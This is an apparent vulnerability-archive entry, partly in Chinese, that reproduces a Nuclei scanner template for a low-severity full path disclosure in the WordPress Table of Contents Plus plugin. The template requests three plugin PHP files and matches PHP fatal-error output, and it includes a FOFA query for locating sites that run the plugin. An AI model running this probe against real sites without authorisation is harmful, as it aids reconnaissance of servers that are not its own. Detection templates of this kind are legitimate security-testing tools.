---
title: 'wp-table-of-contents-plus-fpd: WordPress Table of Contents Plus - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: wp-table-of-contents-plus-fpd
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-table-of-contents-plus-fpd.yaml
biupoc_url: https://poc.biu.life/ti/fq3nPy16iInXwSWp-WcT1XgZa5ApWU8Sg_RsZ9gxLNycUH_gnKlf3Z37qA-I7J9Jo7lmb-eGC743l02JNut4mbY4rH_l53w9KJHlC9jDZmSRbLOS0iXEmRIDJkt8NvqqR3JI
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-table-of-contents-plus-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-table-of-contents-plus-full-path-disclosure_28401
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-table-of-contents-plus-full-path-disclosure_28376
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-table-of-contents-plus-fpd.yaml
- https://wordpress.org/plugins/table-of-contents-plus/
- https://wpscan.com/plugin/table-of-contents-plus/
---

# wp-table-of-contents-plus-fpd: WordPress Table of Contents Plus - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fq3nPy16iInXwSWp-WcT1XgZa5ApWU8Sg_RsZ9gxLNycUH_gnKlf3Z37qA-I7J9Jo7lmb-eGC743l02JNut4mbY4rH_l53w9KJHlC9jDZmSRbLOS0iXEmRIDJkt8NvqqR3JI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp-table-of-contents-plus-fpd
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Table of Contents Plus plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-table-of-contents-plus-fpd

info:
  name: WordPress Table of Contents Plus - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress Table of Contents Plus plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/table-of-contents-plus/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: table-of-contents-plus
    framework: wordpress
    fofa-query: body="/wp-content/plugins/table-of-contents-plus/"
  tags: wp,wordpress,wp-plugin,fpd,toc,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/table-of-contents-plus/includes/class.toc.php"
      - "{{BaseURL}}/wp-content/plugins/table-of-contents-plus/admin/class.admin.php"
      - "{{BaseURL}}/wp-content/plugins/table-of-contents-plus/front.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Fatal error"
          - "table-of-contents-plus"
          - "Uncaught Error:"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c621638b5639c06c0d947606a2f735d055614f83f66396ed3d658b6a4b2c2e3e02204c93ccf73926ff139fa9c32ce462e9609d242fd45c04b68ac6ea2a8296870680:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-table-of-contents-plus-fpd-wordpress-table-of-contents-plus-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-table-of-contents-plus-fpd-wordpress-table-of-contents-plus-full-path-disclosure.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-table-of-contents-plus-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-table-of-contents-plus-full-path-disclosure_28401
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-table-of-contents-plus-full-path-disclosure_28376
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-table-of-contents-plus-fpd.yaml
- https://wordpress.org/plugins/table-of-contents-plus/
- https://wpscan.com/plugin/table-of-contents-plus/
